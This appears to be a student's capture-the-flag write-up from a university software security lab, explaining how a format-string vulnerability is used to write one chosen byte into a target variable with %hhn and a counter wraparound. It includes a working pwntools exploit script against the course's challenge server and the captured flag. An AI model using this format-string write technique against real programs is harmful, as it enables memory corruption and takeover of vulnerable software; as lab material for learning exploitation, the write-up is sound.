# Write a specific byte

## Context

On this one the goal was to write a specific value on the target whose the most significant byte is 2.

## How did I got the flag

I basically used the same code as the past challenge, just used the tip given on the README, that it was to apply modifiers to format strings so I used the %hhn to write a single byte, also there was a tip for the most significant byte, which was on the position + 3.

Finally, a single byte can stores up to 256 characteres so I knew that I already had 4 on the address, so to the counter be equal to 2 I had to do a wraparound, added more 254 chars, totalizing 258, so the counter went back to 2 which was the necessary value for the server to give me the flag

```python
from pwn import *

SERVER = "challenges.pedroadao.org"
PORT = 25195

s = remote(SERVER, PORT, timeout=9999) # Estabilish the connection.

elf = ELF("/home/gustavo17/Documents/Segurança de Software (VSDD)/LAB 7/05_write_specific_byte")
target_address = elf.symbols['target']

# Uso o p32() para inverter o endereço.
msg = p32(target_address + 3) +b'%254x' b'%7$hhn'   # Little-endian Em x86 o byte menos siguinificativo vem primeiro, então o endereço fica invertido.

s.sendline(msg)
resposta = s.recvall()

print(resposta)
```

## Flag 

SSof{and_write_BIG_numbers}